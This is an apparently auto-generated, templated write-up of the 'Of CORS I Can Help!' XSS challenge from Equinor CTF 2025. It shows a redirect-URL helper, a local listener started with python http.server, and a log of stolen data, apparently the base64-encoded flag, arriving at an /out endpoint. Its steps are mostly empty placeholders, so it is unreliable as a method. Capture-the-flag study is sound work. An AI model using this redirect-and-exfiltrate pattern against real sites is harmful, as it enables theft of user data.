# Imported HTML

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BB713E2D2C69D2DA`
> Repository: ept-team/equinor-ctf-2025
> Original path: writeups/web/Of CORS I Can Help!/Norske Nøkkelsnikere/README.md
> Source: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/web/Of%20CORS%20I%20Can%20Help!/Norske%20Nøkkelsnikere/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Equinor CTF 2025
**Difficulty:** 

## Description

Public equinor ctf 2025 write-up for Imported HTML.

## Concept

Public equinor ctf 2025 write-up for Imported HTML.

## Objective

Reproduce the documented solution for Imported HTML and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, file, cyberchef

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```js
function buildGotoUrl(fragment) {
 const target = `/static/index.html#${fragment}`;
 return `/goto?url=${encodeURIComponent(target)}`;
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
┌──(kali㉿kali)-[~/test]
└─$ python3 -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** [13/Nov/2025 17:52:08] "GET / HTTP/1.1" 200 -
[13/Nov/2025 17:52:08] "GET /out?data=eyJmbGFnIjoiRVBUe0NPUlNfdDB0YWxseV90clU1dDVfeTB1fSJ9 HTTP/1.1" 404 -

## Source

- Repository: `ept-team/equinor-ctf-2025`
- Path: `writeups/web/Of CORS I Can Help!/Norske Nøkkelsnikere/README.md`
- Commit: `98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d`
- URL: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/web/Of%20CORS%20I%20Can%20Help!/Norske%20Nøkkelsnikere/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
